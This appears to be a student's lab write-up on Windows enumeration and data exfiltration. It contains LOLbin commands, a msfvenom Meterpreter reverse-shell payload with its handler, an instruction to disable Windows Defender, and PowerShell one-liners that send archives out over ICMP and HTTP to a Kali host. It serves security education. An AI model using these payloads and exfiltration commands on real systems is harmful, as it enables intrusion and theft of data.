# Contents:

* ### **[Task 1: Enumeration](https://github.com/aljimenez28/SEC-335/wiki/Staging-and-Exfiltration/#task-1-enumeration-1)**

* ### **[Task 2: Exfiltration via C2 Channel](https://github.com/aljimenez28/SEC-335/wiki/Staging-and-Exfiltration/#task-2-exfiltration-via-c2-channel-1)**

* ### **[Task 3: Archive Decompression and Verification](https://github.com/aljimenez28/SEC-335/wiki/Staging-and-Exfiltration#task-3-archive-decompression-and-verification-1)**

* ### **[Task 4: Non-Standard Protocol Exfiltration](https://github.com/aljimenez28/SEC-335/wiki/Staging-and-Exfiltration#task-4-non-standard-protocol-exfiltration)**

***


# Task 1: Enumeration
<img width="550" height="150" alt="image" src="https://github.com/user-attachments/assets/af5b413b-4d7a-4987-ac49-72b49ce5d91d" />




## Enumeration Commands

[Enumeration.ps1!](https://github.com/aljimenez28/SEC-335/blob/main/enumerate.ps1)

My enumeration script that I made in notepad:

<img width="556" height="275" alt="image" src="https://github.com/user-attachments/assets/dcbf336b-b5c6-4361-9c43-081c6c7807c0" />


***

### **LOLbin Command #1:**
```
wmic qfe list brief
```

<img width="928" height="124" alt="image" src="https://github.com/user-attachments/assets/b6a35a6d-fee9-4839-b19d-a35790c2bbab" />


**What it gathers:**

This command gathers the updates installed on the machine, when they were installed, the hotfix, and who they were installed by

**Why an attacker wants it:**

This is essential for an attacker because if a system is out of date or missing an update, it could have vulnerabilities and other possible exploits


### **LOLbin Command #2**
```
cmd /c set
```

<img width="1006" height="560" alt="image" src="https://github.com/user-attachments/assets/27528d2e-8746-403a-a205-193d6ce47fca" />


**Why is this important to an attacker:**

``set`` is used to display the system's variables. ``/c`` makes sure that the window is closed right after it is run and this could be useful for an attacker if they are running a script in the background.


### LOLbin command #3
```
netsh interfact show interface
```

<img width="520" height="82" alt="image" src="https://github.com/user-attachments/assets/43d02aff-b7bb-4a27-8d83-df0af683d3c0" />


**What it gathers:**

Shows the network interfaces on the Windows system and their administrative/connection status


**Why an attacker wants it:**

It can reveal which network interfaces are present and which ones are currently connected, helping an attacker understand the host's network environment.

### LOLbin Command #4: net.exe
```
C:\Windows\system32\net.exe stop "samss" /y
```

<img width="502" height="72" alt="image" src="https://github.com/user-attachments/assets/8d7487a9-ec64-441e-995b-b69abab1e13a" />


**Why is this important to an attacker:**

This command has the ability to stop or pause services on the target system.


### LOLbin Command #5:
```
nslookup firefox.com
```

<img width="250" height="124" alt="image" src="https://github.com/user-attachments/assets/7fd00efd-4cca-4a7c-927f-45ff06b3c643" />


**Why could this be useful for an attacker:**

This is useful because it reveals the DNS server that is being used by the machine.



***


### Compression

After completing all enumeration commands, compress all output files into one archive using each of these compression tools from the “Lab Environment Setup.”

* Switch to WindowsISE, type in [the following script](https://github.com/aljimenez28/SEC-335/blob/main/enum.ddf) and make it into a .dds file. Then type in the ``Compress-Archive`` command below to compress it into a zip file

```
Compress-Archive -Path C:\temp\*.txt -DestinationPath C:\temp\archives\enum_out_pscompress.zip
```

<img width="890" height="457" alt="image" src="https://github.com/user-attachments/assets/4d1d5f94-6f83-486c-a37b-d53b73cb0573" />


* Here, 7zip was the method of compression

```
"C:\Program Files\7-zip\7z.exe" a -tzip C:\temp\archives\enum_out_7z.zip C:\temp\*.txt
```

<img width="872" height="252" alt="image" src="https://github.com/user-attachments/assets/ddc3a22e-aedf-4df1-8b94-f2a52502133a" />

* Here I used tar to compress the file into a zip file and then used ``%errorlevel%`` to confirm that the file was made

```
tar -czvf C:\temp\archives\enum_out.tar.gz -C C:\temp *.txt
```

<img width="649" height="76" alt="image" src="https://github.com/user-attachments/assets/e692cae3-c29e-4db1-a594-fec89510d229" />



* Here the file was compressed in a .cab format using this command:

```
makecab /f C:\temp\enum.ddf
```

<img width="448" height="146" alt="image" src="https://github.com/user-attachments/assets/ba197430-3006-4813-a246-6cd243a4db09" />

* The proper result: 

<img width="596" height="160" alt="image" src="https://github.com/user-attachments/assets/af897c4d-cfa7-4573-aba9-54567d71ec68" />









# Task 2: Exfiltration via C2 Channel

Objective: Establish a reverse shell and exfiltrate the compressed archives to your C2 server.

<img width="624" height="135" alt="image" src="https://github.com/user-attachments/assets/041b4fa7-5d5b-440e-ab2e-f1ceb1b72990" />


## Part A: Reverse Shell Setup

### 1. Generate a Meterpreter payload for your Windows VM and don’t use port 4444.
> In your Kali VM run the following command
```
msfvenom -p windows/x64/meterpreter/reverse_tcp LHOST=<KALI_IP> LPORT=5555 -f exe > exfil.exe
python3 -m http.server 8000
```

<img width="640" height="314" alt="Screenshot 2026-10-02 200606" src="https://github.com/user-attachments/assets/4157a62d-1823-4c7a-8d97-a62831b573ba" />

* Use the curl command
> Windows Machine

```
curl.exe http://10.0.17.49:8000/exfil.exe -o exfil.exe
```

<img width="649" height="158" alt="Screenshot 2026-10-02 200805" src="https://github.com/user-attachments/assets/393343fd-35a4-4952-b49b-2f97bea228a9" />

### 2. Start a listener on your Kali/C2 server

* Open msf console with ``msfconsole -q`` and then input the following series of commands:

```
use exploit/multi/handler
set payload windows/x64/meterpreter/reverse_tcp
set LHOST 10.0.17.47
set LPORT 5555
set ExitOnSession false
exploit -j
```

<img width="621" height="316" alt="Screenshot 2026-10-02 201328" src="https://github.com/user-attachments/assets/5aecd177-2b1d-434e-9615-0ec0e1293903" />

> 🚨Don't forget to DISABLE Windows Defender🚨


### 3. Run the payload on your Windows VM and verify you get a Meterpreter session


* Run ``exfil.exe`` on Windows

<img width="244" height="60" alt="Screenshot 2026-10-02 201413" src="https://github.com/user-attachments/assets/739eee42-1b15-4301-8341-2e33eae18292" />


* Check to see if the session was created with ``sessions -l``

<img width="620" height="175" alt="Screenshot 2026-10-02 202356" src="https://github.com/user-attachments/assets/88f65944-e1bb-477b-bed2-57be23233377" />

<img width="633" height="80" alt="Screenshot 2026-10-02 202519" src="https://github.com/user-attachments/assets/e0a85e06-45b2-4631-bad9-9cec00d8fd5e" />

> I believe Kali says that a meterpreter session has opened under ``exploit -j`` after the session is created aswell


* Start the session using ``sessions -i 1``

<img width="364" height="75" alt="Screenshot 2026-10-02 203608" src="https://github.com/user-attachments/assets/9a2ce490-ab79-4ddb-924d-19fcaeae31b7" />



## Part B: File Exfiltration

1. Use the download command to transfer each archive from C:\temp\ to your c2 server

```
download -r C:\\temp\\archives /tmp
```

<img width="627" height="181" alt="Screenshot 2026-10-02 204150" src="https://github.com/user-attachments/assets/8b98b05d-0129-42a3-b698-0ae6759c4907" />


2. Verify each file transferred completely to your c2

```
ls -la /tmp
```

<img width="632" height="379" alt="Screenshot 2026-10-02 204322" src="https://github.com/user-attachments/assets/5387a2e3-d60b-4608-9960-114dc5f96d84" />







# Task 3: Archive Decompression and Verification

Objective: Decompress each archive on Linux and verify data integrity.

<img width="616" height="219" alt="Screenshot 2026-10-02 204753" src="https://github.com/user-attachments/assets/2a86e6a9-29e3-4859-8bdd-f421d42f2db1" />


## 🌟 Prerequisites 

* Install 7zip-full

```
sudo apt install p7zip-full -y
```

<img width="592" height="148" alt="Screenshot 2026-10-02 205119" src="https://github.com/user-attachments/assets/8a160393-678e-463d-9c68-9025c436c575" />

* Install cabextract

```
sudo apt install cabextract -y
```
<img width="636" height="505" alt="Screenshot 2026-10-02 205205" src="https://github.com/user-attachments/assets/a83b8d31-50f7-49ea-8da0-68d2ead2f5a5" />

## [Video](https://drive.google.com/file/d/1kJBI1DHCoL8TY6tGpjhr7dJPUQqkIyQH/view?usp=sharing) showing decompression commands running

* Destination folders need to be created first

```
mkdir -p ~/Desktop/tar_output ~/Desktop/7z_output ~/Desktop/pscompress_output ~/Desktop/cab_output
```

<img width="692" height="111" alt="Screenshot 2026-10-02 205456" src="https://github.com/user-attachments/assets/ef2f51ee-6f53-448b-90a1-4c063bf1a804" />


* These commands are the ones used to decompress the archives on Kali

```
cd ~/tmp
unzip enum_out_7z.zip -d ~/Desktop/7z_output/
unzip enum_output_pscompress.zip -d ~/Desktop/pscompress_output/
cabextract enum_output.cab -d ~/Desktop/cab_output/
tar -xzvf enum_out.tar.gz -C ~/Desktop/tar_output/
```

## Show that one file from each archive is opened and readable

* tar_output

<img width="625" height="452" alt="Screenshot 2026-10-02 211644" src="https://github.com/user-attachments/assets/15f92384-4984-4441-ade4-3e0f7cac15c7" />

* 7z_output

<img width="560" height="434" alt="Screenshot 2026-10-02 211745" src="https://github.com/user-attachments/assets/af3243af-e537-4911-a05f-d27172c48ba5" />


* pscompress_output

<img width="598" height="483" alt="Screenshot 2026-10-02 211846" src="https://github.com/user-attachments/assets/6c5453a9-5fb3-4930-8390-4ca38e8c635d" />

* cab_output

<img width="528" height="387" alt="Screenshot 2026-10-02 211932" src="https://github.com/user-attachments/assets/5de774ff-d98b-4552-ab7f-4cda165cee62" />







# Task 4: Non-Standard Protocol Exfiltration

Objective: Exfiltrate data using protocols not typically used for file transfer.

<img width="620" height="132" alt="Screenshot 2026-10-02 212708" src="https://github.com/user-attachments/assets/02e90696-1037-448b-bcff-28193ab729de" />

## Your Task:

1. Research two non-standard exfiltration methods (choose from ICMP, DNS, SMTP, or others)
2. Set up the tools on your C2 server - the tools may already be on Kali like dnscat2
3. Exfiltrate one of your archives from the Windows VM to your Kali server using each method
4. Decompress the exfiltrated archive and verify the contents are readable by showing the contents of 1 file.

<img width="639" height="488" alt="image" src="https://github.com/user-attachments/assets/51c02373-c2b0-458e-a83b-bbe1e70428f4" />

## [Video](https://drive.google.com/file/d/1uQZku97aiqF6UzUnlADkazMXu2n0PXt6/view?usp=sharing) of each exfiltration method working

## 🌟 Prerequisites

### Make file for scripts for HTTP and ICMP listener

<img width="603" height="70" alt="image" src="https://github.com/user-attachments/assets/933806c7-ba91-4cd3-b1f0-acdc34e73251" />

> Don't forget to change the permissions and make them executable

[ICMPListener.py](https://github.com/aljimenez28/SEC-335/blob/main/ICMPListener.py)

[HTTPListener.py](https://github.com/aljimenez28/SEC-335/blob/main/HTTPListener.py)


## ICMP

### 1. Execute ICMP listener using ``sudo ./ICMPListener.py``

<img width="583" height="73" alt="image" src="https://github.com/user-attachments/assets/8a08cb79-f1b7-4d2f-a68b-bef1cd8ace1f" />

### 2. Go to Windows and execute the command to send the data

```
$ping = New-Object System.Net.Networkinformation.ping; foreach($Data in Get-Content -Path "C:/temp/output_7za.zip" -Encoding Byte -ReadCount 1024) { $ping.Send("10.0.17.36", 1500, $Data) }
```

<img width="842" height="596" alt="image" src="https://github.com/user-attachments/assets/92acf402-b53a-4f55-87a9-e64b9e373b5f" />


> This command states that for each piece of data in the the path C:/temp/archives/enum_out_7z.zip, it will send it to the ip address 10.0.17.47

* If you check kali, you should have output stating "Got chunk"

<img width="604" height="297" alt="image" src="https://github.com/user-attachments/assets/3dabfe0c-7be9-4859-b7a7-874599c3a799" />

### 3. Verify the contents of the files are readable

* Unzip the reassembled_output file

```
unzip reassembled_output -d icmp_output
```

<img width="398" height="258" alt="image" src="https://github.com/user-attachments/assets/9d1ede1e-4c56-429a-b132-b6a1886a552e" />

* Go into the icmp_output directory and check for the files

<img width="944" height="124" alt="image" src="https://github.com/user-attachments/assets/dc321756-ea70-4797-9e8c-ce6759585846" />

* Open file and check to see if contents are readable

<img width="492" height="499" alt="image" src="https://github.com/user-attachments/assets/24045f42-b01a-4889-99b7-c6246c98fe87" />




## HTTP

### 1. Execute HTTP listener using ``sudo ./HTTPListener.py``

<img width="956" height="167" alt="image" src="https://github.com/user-attachments/assets/69bc845a-1c9d-4a39-8577-b77e4d106938" />

### 2. Make sure bytes are readable and invoke the web request

* Bytes command

```
$bytes = [System.IO.File]::ReadAllBytes("C:\temp\archives\enum_out_7z.zip")
```

* Web Request command

```
Invoke-WebRequest -Uri "http://10.0.17.47:8080/upload" -Method POST -Body $bytes -ContentType "application/octet-stream"
```

<img width="842" height="346" alt="image" src="https://github.com/user-attachments/assets/7466d421-4239-4bfd-a42a-546d22d4d632" />



### 3. Verify the files were sent and that the files are readable

* It should say that there were bytes received in the HTTP listener

<img width="969" height="228" alt="image" src="https://github.com/user-attachments/assets/d2b7508c-de74-4086-96c1-21e4d202e7c2" />


* Unzip recieved_file

```
unzip receieved_file -d output_http
```

<img width="395" height="255" alt="image" src="https://github.com/user-attachments/assets/f821c09d-3168-4ed6-801c-7bd9a157739f" />


* Go to output_http directory and look inside a file to see if it's readable

<img width="919" height="562" alt="image" src="https://github.com/user-attachments/assets/f1b4d795-8f47-4922-906c-702b56b34f83" />
